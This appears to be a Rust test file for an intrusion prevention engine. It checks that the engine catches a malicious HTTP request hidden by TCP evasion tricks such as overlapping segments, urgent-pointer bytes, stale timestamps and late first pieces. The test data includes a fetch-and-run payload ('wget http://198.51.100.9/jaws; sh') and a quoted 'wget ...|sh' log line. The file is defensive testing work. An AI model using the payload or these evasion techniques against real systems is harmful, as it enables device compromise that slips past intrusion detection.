//! What different receivers make of the same packets. All data is generated and harmless.
use karamazov_ips::engine::{Engine, Settings, Verdict};
use karamazov_ips::packet::{ACK, SYN, URG};
use karamazov_ips::rules::{Loaded, Net};

const RULES: &str = include_str!("../../../../openwrt/karamazov-ips/files/ips.rules");
const REQUEST: &[u8] = b"GET /shell?cd+/tmp;rm+-rf+*;wget+http://198.51.100.9/jaws;sh+/tmp/jaws HTTP/1.1\r\n\
    Host: d.example\r\n\r\n";
const SIZE: usize = 7;

struct Lab {
    engine: Engine,
    prevent: bool,
    outward: bool,
    port: u16,
    now: u64,
    alerts: usize,
    stopped: usize,
}

impl Lab {
    fn new(prevent: bool, outward: bool) -> Lab {
        let mut loaded = Loaded::default();
        loaded.add(RULES, 1000);
        let settings = Settings {
            prevent,
            home: vec![Net::parse("192.168.0.0/16").unwrap()],
            max_flows: 4096,
            max_held: 4 << 20,
            spared: Vec::new(),
        };
        Lab {
            engine: Engine::new(loaded.rules, settings),
            prevent,
            outward,
            port: 4000,
            now: 1000,
            alerts: 0,
            stopped: 0,
        }
    }

    fn packet(
        &mut self,
        reply: bool,
        seq: u32,
        flags: u8,
        urgent: u16,
        clock: Option<u32>,
        data: &[u8],
    ) -> bool {
        self.now += 2;
        let (outside, inside) = ([203, 0, 113, 5], [192, 168, 1, 10]);
        let (client, server) = if self.outward {
            (inside, outside)
        } else {
            (outside, inside)
        };
        let ends = [(client, self.port), (server, 80u16)];
        let (from, to) = (ends[usize::from(reply)], ends[usize::from(!reply)]);
        let ack = if reply { 1000 } else { 5000u32 };
        let mut options = Vec::new();
        if let Some(c) = clock {
            options.extend([1, 1, 8, 10]);
            options.extend(c.to_be_bytes());
            options.extend(c.to_be_bytes());
        }
        let mut p = vec![0x45, 0];
        p.extend(((40 + options.len() + data.len()) as u16).to_be_bytes());
        p.extend([0, 0, 0, 0, 64, 6, 0, 0]);
        p.extend(from.0);
        p.extend(to.0);
        p.extend(from.1.to_be_bytes());
        p.extend(to.1.to_be_bytes());
        p.extend(seq.to_be_bytes());
        p.extend(ack.to_be_bytes());
        // In prevent, the firewall clears the urgent mark before the packet is read.
        let flags = if self.prevent { flags & !URG } else { flags };
        p.extend([(5 + options.len() as u8 / 4) << 4, flags, 4, 0, 0, 0]);
        p.extend(urgent.to_be_bytes());
        p.extend(options);
        p.extend(data);
        let mut alerts = Vec::new();
        let verdict = self.engine.packet(&p, reply, self.now, &mut alerts);
        self.alerts += alerts.len();
        self.stopped += usize::from(verdict != Verdict::Pass);
        verdict == Verdict::Pass
    }

    fn open(&mut self, clock: Option<u32>) {
        self.packet(true, 4999, SYN | ACK, 0, clock, b"");
        self.packet(false, 1000, ACK, 0, clock, b"");
    }

    fn data(&mut self, at: usize, clock: Option<u32>, data: &[u8]) -> bool {
        self.packet(false, 1000 + at as u32, ACK, 0, clock, data)
    }

    /// Data that the receiver does not read, or not in this form.
    fn noise(&mut self, at: usize, clock: Option<u32>, data: &[u8]) {
        let before = self.stopped;
        self.data(at, clock, data);
        self.stopped = before;
    }

    fn pieces(&mut self, base: usize, clock: Option<u32>, data: &[u8], size: usize) {
        for (i, piece) in data.chunks(size).enumerate() {
            self.data(base + i * size, clock, piece);
        }
    }
}

/// The request reaches the device, so there must be an alert, or in prevent it must be held back.
fn seen(name: &str, outward: bool, only_detect: bool, deliver: impl Fn(&mut Lab)) -> bool {
    let mut good = true;
    for prevent in [false, true] {
        if prevent && only_detect {
            continue;
        }
        let mut lab = Lab::new(prevent, outward);
        deliver(&mut lab);
        if lab.alerts == 0 && lab.stopped == 0 {
            println!("HIDDEN: {name}, prevent {prevent}");
            good = false;
        }
    }
    good
}

#[test]
fn no_receiver_reads_what_was_not_searched() {
    let mut good = true;
    let mut check = |name: &str, outward: bool, only_detect: bool, f: &dyn Fn(&mut Lab)| {
        good &= seen(name, outward, only_detect, f);
    };
    // The receiver acknowledges every second packet, so a whole repeat sets its clock, and what comes next is too old.
    check("a clock set by a repeat", false, false, &|lab| {
        lab.open(Some(100));
        lab.data(0, Some(101), &REQUEST[..SIZE]);
        lab.noise(0, Some(900_000), &REQUEST[..SIZE - 1]);
        for i in 0..4 {
            lab.noise(SIZE + 50 * i, Some(102), &[b'a'; 50]);
        }
        lab.pieces(SIZE, Some(900_001), &REQUEST[SIZE..], SIZE);
    });
    check("data that differs", false, false, &|lab| {
        lab.open(None);
        lab.data(0, None, &REQUEST[..SIZE]);
        for i in 0..4 {
            lab.noise(SIZE + 50 * i, None, &[b'a'; 50]);
        }
        lab.pieces(SIZE, None, &REQUEST[SIZE..], SIZE);
    });
    check("waiting data replaced by a larger packet", false, false, &|lab| {
        lab.open(None);
        for i in 1..REQUEST.len() / SIZE {
            lab.noise(i * SIZE + 1, None, b"aaa");
        }
        for (i, piece) in REQUEST.chunks(SIZE).enumerate().skip(1) {
            lab.data(i * SIZE, None, piece);
        }
        lab.data(0, None, &REQUEST[..SIZE]);
    });
    check(
        "old clock after 70 KB, for a device that ignores clocks",
        false,
        true,
        &|lab| {
            lab.open(Some(100));
            let head = b"POST /a HTTP/1.1\r\nHost: d\r\nContent-Length: 70000\r\n\r\n";
            lab.data(0, Some(1000), head);
            lab.pieces(head.len(), Some(1000), &[b'a'; 70_000], 1400);
            let base = head.len() + 70_000;
            for (i, piece) in REQUEST.chunks(SIZE).enumerate() {
                lab.data(base + i * SIZE, Some(if i % 2 == 0 { 1000 } else { 500 }), piece);
            }
        },
    );
    let urgent = |inline: bool, beyond: bool, overlap: bool, backwards: bool| {
        move |lab: &mut Lab| {
            lab.open(None);
            // One urgent byte in each piece: part of the request if the device reads it, one more if it does not.
            let mut wire: Vec<u8> = Vec::new();
            let mut marks: Vec<usize> = Vec::new();
            for piece in REQUEST.chunks(SIZE) {
                if inline {
                    marks.push(wire.len() + 3.min(piece.len() - 1));
                    wire.extend(piece);
                } else {
                    wire.extend(&piece[..piece.len() / 2]);
                    marks.push(wire.len());
                    wire.push(b'~');
                    wire.extend(&piece[piece.len() / 2..]);
                }
            }
            let mut packets = Vec::new();
            let mut from = 0usize;
            for i in 0..marks.len() {
                let to = if i + 1 < marks.len() {
                    marks[i + 1] - 1
                } else {
                    wire.len()
                };
                let (start, mark) = if beyond {
                    (from, marks.get(i + 1).copied().unwrap_or(marks[i]))
                } else {
                    (from, marks[i])
                };
                let start = if overlap { start.saturating_sub(2) } else { start };
                packets.push((start, (mark + 1 - start) as u16, wire[start..to].to_vec()));
                from = to;
            }
            if backwards {
                packets.reverse();
            }
            if beyond {
                // The first mark needs a packet of its own.
                packets.insert(0, (0, marks[0] as u16 + 1, Vec::new()));
            }
            for (at, mark, data) in packets {
                lab.packet(false, 1000 + at as u32, ACK | URG, mark, None, &data);
            }
        }
    };
    for inline in [false, true] {
        for way in 0..8 {
            let (beyond, overlap, backwards) = (way & 1 != 0, way & 2 != 0, way & 4 != 0);
            let name = format!(
                "urgent: read {inline}, mark ahead {beyond}, overlap {overlap}, backwards {backwards}"
            );
            check(&name, false, true, &urgent(inline, beyond, overlap, backwards));
        }
    }
    for size in [1, 2, 7, 24] {
        let name = format!("first piece late, pieces of {size}");
        check(&name, false, false, &|lab| {
            lab.open(None);
            let parts: Vec<_> = REQUEST.chunks(size).enumerate().skip(1).collect();
            for (n, (i, piece)) in parts.iter().enumerate() {
                if n == parts.len() / 5 {
                    lab.now += 1100;
                }
                lab.data(i * size, None, piece);
            }
            lab.data(0, None, &REQUEST[..size]);
        });
    }
    check("first piece late, 8 KB of headers behind", false, false, &|lab| {
        lab.open(None);
        let padding = format!("\r\n{}", format!("X-A: {}\r\n", "a".repeat(59)).repeat(120));
        let q = String::from_utf8(REQUEST.to_vec())
            .unwrap()
            .replacen("\r\n", &padding, 1);
        let q = q.as_bytes();
        lab.data(100, None, &q[100..200]);
        lab.now += 1100;
        lab.pieces(200, None, &q[200..], 300);
        lab.data(0, None, &q[..100]);
    });
    check("the same ports again", true, false, &|lab| {
        for i in 0..5 {
            lab.data(5 * i, None, b"hello");
        }
        lab.now += 30_000;
        for (i, piece) in REQUEST.chunks(SIZE).enumerate() {
            lab.data(800_000_000 + i * SIZE, None, piece);
        }
    });
    check("data from far away between the pieces", true, false, &|lab| {
        for (i, piece) in REQUEST.chunks(SIZE).enumerate() {
            lab.noise(800_000_000 + i * 1000, None, b"hello");
            lab.data(i * SIZE, None, piece);
        }
    });
    check(
        "a made up greeting, and what the device reads in its place",
        false,
        false,
        &|lab| {
            lab.open(None);
            let mut hello = vec![22, 3, 1, 0, 60, 1, 0, 0, 56, 3, 3];
            hello.extend([7; 32]);
            hello.extend([
                0, 0, 2, 0x13, 1, 1, 0, 0, 13, 0, 0, 0, 9, 0, 7, 0, 0, 4, b'd', b'.', b'e', b'x',
            ]);
            lab.noise(0, None, &hello);
            lab.pieces(0, None, REQUEST, SIZE);
        },
    );
    assert!(good);
}

/// Contents that are kept count, whatever kind of packet brought them.
#[test]
fn memory_has_a_limit() {
    for prevent in [false, true] {
        let mut lab = Lab::new(prevent, false);
        lab.open(Some(1000));
        for i in 0..200 {
            lab.data(1 + 3000 * i, Some(500), &[b'a'; 1000]);
        }
        let (held, _) = lab.engine.held();
        assert!(prevent || held > 20_000, "{held}");
        assert!(held < 120_000, "{held}");
    }
}

struct Dice(u64);

impl Dice {
    fn roll(&mut self, n: usize) -> usize {
        self.0 = self.0.wrapping_add(0x9e37_79b9_7f4a_7c15);
        let mut z = self.0;
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
        ((z ^ (z >> 31)) % n.max(1) as u64) as usize
    }
}

/// Reads as Linux does: the first version of each byte, nothing with an old clock value, no bytes marked as urgent.
struct Device {
    got: Vec<Option<u8>>,
    next: usize,
    acknowledged: usize,
    /// Acknowledges after so many packets.
    lazy: usize,
    waiting: usize,
    clock: u32,
    marks: Vec<usize>,
}

impl Device {
    fn take(&mut self, at: usize, clock: Option<u32>, mark: Option<usize>, data: &[u8]) {
        if clock.is_some_and(|c| self.clock.wrapping_sub(c) as i32 > 1) || at + data.len() < self.acknowledged
        {
            return;
        }
        if let Some(c) = clock {
            if at <= self.acknowledged && c.wrapping_sub(self.clock) as i32 >= 0 {
                self.clock = c;
            }
        }
        if let Some(m) = mark.filter(|&m| m >= self.next) {
            self.marks.push(m);
        }
        if self.got.len() < at + data.len() {
            self.got.resize(at + data.len(), None);
        }
        for (i, b) in data.iter().enumerate() {
            self.got[at + i].get_or_insert(*b);
        }
        while self.got.get(self.next).is_some_and(Option::is_some) {
            self.next += 1;
        }
        self.waiting += 1;
        if self.waiting >= self.lazy {
            self.waiting = 0;
            self.acknowledged = self.next;
        }
    }

    fn read(&self) -> Vec<u8> {
        let left = |i: &usize| !self.marks.contains(i);
        (0..self.next).filter(left).filter_map(|i| self.got[i]).collect()
    }
}

/// More cases: CASES=1000000 SEED=7 cargo test --release --test receivers
#[test]
fn random_receivers() {
    let setting = |name: &str, other: u64| {
        let value = std::env::var(name).ok().and_then(|s| s.parse().ok());
        value.unwrap_or(other)
    };
    let (cases, seed) = (setting("CASES", 3000), setting("SEED", 1));
    let (mut reached, mut hidden) = ([0u64; 2], Vec::new());
    let mut labs = [Lab::new(false, false), Lab::new(true, false)];
    for case in 0..cases {
        let prevent = case % 2 == 0;
        let mut dice = Dice(seed << 40 | case);
        let lab = &mut labs[usize::from(prevent)];
        lab.alerts = 0;
        lab.now += 200_000;
        lab.engine.tidy(lab.now);
        lab.port = if lab.port > 60_000 { 1024 } else { lab.port + 1 };
        let clocks = dice.roll(3) > 0;
        lab.open(clocks.then_some(1000));
        let mut device = Device {
            got: Vec::new(),
            next: 0,
            acknowledged: 0,
            lazy: 1 + dice.roll(3),
            waiting: 0,
            clock: 1000,
            marks: Vec::new(),
        };
        // In detect one trick for each case: with several, nobody can know which version the device has read.
        let trick = dice.roll(6);
        let does = |n: usize, dice: &mut Dice| (prevent || trick == n) && dice.roll(3) == 0;
        let mut wire = Vec::new();
        for _ in 0..dice.roll(3) {
            let size = dice.roll(2500);
            wire.extend(format!("POST /a HTTP/1.1\r\nHost: d\r\nContent-Length: {size}\r\n\r\n").bytes());
            wire.extend((0..size).map(|_| b'a' + dice.roll(26) as u8));
        }
        wire.extend(REQUEST);
        let end = wire.len() - 1;
        let most = [40, 1400][dice.roll(2)];
        let size = 2 + dice.roll(most);
        let mut parts: Vec<(usize, usize)> = (0..wire.len())
            .step_by(size)
            .map(|at| (at, (at + size + dice.roll(size)).min(wire.len())))
            .collect();
        match dice.roll(4) {
            0 => {
                let (a, b) = (dice.roll(parts.len()), dice.roll(parts.len()));
                parts.swap(a, b);
            }
            1 if parts.len() < 20 => parts.reverse(),
            2 => {
                let part = parts.remove(dice.roll(parts.len()));
                parts.push(part);
            }
            _ => {}
        }
        let mut now = 1001;
        let mut queue: std::collections::VecDeque<_> = parts.into_iter().map(|p| (p, 0)).collect();
        while let Some(((from, to), tries)) = queue.pop_front() {
            now += 3;
            if dice.roll(12) == 0 {
                lab.now += 1100;
            }
            let clock = |c: u32| clocks.then_some(c);
            let junk = vec![b'a' + dice.roll(26) as u8; 1 + dice.roll(300)];
            let near = from.saturating_sub(dice.roll(20));
            let new = |d: &Device, at: usize| !d.got.iter().skip(at).take(junk.len()).any(Option::is_some);
            if clocks && does(1, &mut dice) && lab.data(near, clock(1), &junk) {
                device.take(near, clock(1), None, &junk);
            }
            if clocks && does(2, &mut dice) && device.next > 4 {
                // A repeat from the future, then junk that is older.
                now += 5000;
                let at = device.next - 3;
                let again: Vec<u8> = (at..device.next).filter_map(|i| device.got[i]).collect();
                if lab.data(at, clock(now), &again) {
                    device.take(at, clock(now), None, &again);
                }
                if (prevent || new(&device, device.next)) && lab.data(device.next, clock(now - 3000), &junk) {
                    device.take(device.next, clock(now - 3000), None, &junk);
                }
            }
            if does(3, &mut dice) {
                // Lost behind the router. In detect only in front of the real data, as nobody can tell otherwise.
                if prevent || new(&device, from) {
                    lab.data(from, clock(now), &junk);
                }
            }
            if does(4, &mut dice) {
                // After the real data, or something else far away.
                let at = if dice.roll(2) == 0 { near } else { 900_000_000 };
                let known = (at..at + junk.len()).all(|i| device.got.get(i).is_some_and(Option::is_some));
                if (at > end || known) && lab.data(at, clock(now), &junk) && known {
                    device.take(at, clock(now), None, &junk);
                }
            }
            let mark = (does(5, &mut dice) && to < wire.len()).then(|| from + dice.roll(to - from + 30));
            let data = &wire[from..to];
            let (flags, place) = mark.map_or((ACK, 0), |m| (ACK | URG, (m + 1 - from) as u16));
            if lab.packet(false, 1000 + from as u32, flags, place, clock(now), data) {
                device.take(from, clock(now), mark.filter(|_| !prevent), data);
            } else if tries < 4 {
                queue.push_back(((from, to), tries + 1));
            }
        }
        if device.read().ends_with(REQUEST) {
            reached[usize::from(prevent)] += 1;
            if lab.alerts == 0 {
                hidden.push((case, prevent, trick));
            }
        }
    }
    println!(
        "{cases} cases, the request reached the device in {} (detect) and {} (prevent)",
        reached[0], reached[1]
    );
    println!("hidden with seed {seed}: (case, prevent, trick) {hidden:?}");
    // In prevent, only one version of the data can pass. In detect, both reach the device, and a few mixtures of gaps
    // and decoys cannot be told apart.
    assert!(!hidden.iter().any(|h| h.1), "in prevent");
    assert!(hidden.len() as u64 <= 1 + cases / 1000);
}

/// Log lines quote the attacks that other servers saw.
#[test]
fn a_log_collector_may_store_attacks_as_text() {
    let line =
        r#"{"message":"198.51.100.4 - - \"GET /a?x=1;wget http://198.51.100.9/a.sh|sh HTTP/1.1\" 404"}"#;
    let check = |page: &str, stopped: bool| {
        let mut lab = Lab::new(true, false);
        lab.open(None);
        let size = line.len();
        let q = format!("POST {page} HTTP/1.1\r\nHost: d\r\nContent-Length: {size}\r\n\r\n{line}");
        lab.pieces(0, None, q.as_bytes(), 1400);
        assert_eq!(lab.stopped > 0, stopped, "{page}");
    };
    for page in [
        "/_bulk",
        "/logs-1/_bulk?refresh=true",
        "/loki/api/v1/push",
        "/services/collector/event",
        "/api/4/envelope/",
    ] {
        check(page, false);
    }
    for page in [
        "/",
        "/apply.cgi",
        "/_bulk/../apply.cgi",
        "/a/b/_bulk",
        "/apply.cgi?/_bulk",
        "/loki/api/v1/push/x",
        "//_bulk",
    ] {
        check(page, true);
    }
}
